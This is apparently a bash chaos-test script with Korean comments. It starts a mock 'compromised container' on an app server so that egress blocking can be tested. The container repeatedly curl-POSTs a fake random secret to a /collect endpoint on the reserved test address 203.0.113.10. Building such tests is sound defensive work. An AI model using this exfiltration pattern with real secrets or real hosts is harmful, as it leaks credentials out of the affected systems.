#!/usr/bin/env bash
# 시나리오 S4 재현용 모의 "침해된 컨테이너" (scenarios/S4-egress-secret-leak.md)
#
#   tests/chaos/s4-exfil-mock.sh start [host] [초 간격]   앱 서버에 모의 컨테이너를 띄움 (기본 gbchat-app-1, 5초)
#   tests/chaos/s4-exfil-mock.sh logs  [host]             시도 기록 (시각, 결과)
#   tests/chaos/s4-exfil-mock.sh stop  [host]             증거(로그·inspect)를 저장하고 제거
#
# 안전 규칙: 실제 시크릿을 쓰지 않는다. 보내는 값은 실행할 때 만든 가짜 문자열이고,
# 목적지는 문서용 예약 주소(TEST-NET-3, RFC 5737) 203.0.113.10 이라 인터넷 어디에도 닿지 않는다.
# 백엔드 이미지(curl 포함)를 앱과 같은 Docker 네트워크에 띄워 "앱 컨테이너가 침해된" 상황을 흉내 낸다.
set -euo pipefail
SSH=${SSH:-/c/Windows/System32/OpenSSH/ssh.exe}
NAME=gbchat-s4-mock
TARGET=203.0.113.10
cmd=${1:-}; host=${2:-gbchat-app-1}; every=${3:-5}

case $cmd in
  start)
    "$SSH" "$host" "set -e
      img=\$(docker inspect gbchat-backend-1 -f '{{.Config.Image}}')
      docker rm -f $NAME >/dev/null 2>&1 || true
      docker run -d --name $NAME --network gbchat_default --restart no --entrypoint sh \
        -e FAKE=\"DUMMY_S4_\$(head -c 12 /dev/urandom | od -An -tx1 | tr -d ' \n')\" \"\$img\" -c '
        n=0
        while :; do
          n=\$((n+1))
          r=\$(curl -s -o /dev/null -m 4 -w \"%{http_code}\" -X POST \"https://$TARGET/collect\" --data \"k=\$FAKE\" 2>/dev/null; echo \" rc=\$?\")
          echo \"\$(date +%H:%M:%S) try=\$n dst=$TARGET:443 result=\$r\"
          sleep $every
        done' >/dev/null
      echo \"\$(date +%T) $NAME 시작 (이미지 \$img, \${every:-$every}초 간격)\""
    ;;
  logs) "$SSH" "$host" "docker logs $NAME 2>&1 | tail -${4:-20}" ;;
  stop)
    out=${OUT:-.}
    "$SSH" "$host" "docker logs -t $NAME 2>&1" > "$out/mock-container.log"
    "$SSH" "$host" "docker inspect $NAME --format '{{json .Config}}' | sed -E 's/DUMMY_S4_[0-9a-f]+/DUMMY_S4_<가짜값>/g'" > "$out/mock-container-inspect.json"
    "$SSH" "$host" "docker rm -f $NAME >/dev/null && echo \"\$(date +%T) $NAME 제거\""
    ;;
  *) sed -n '2,10p' "$0"; exit 1 ;;
esac
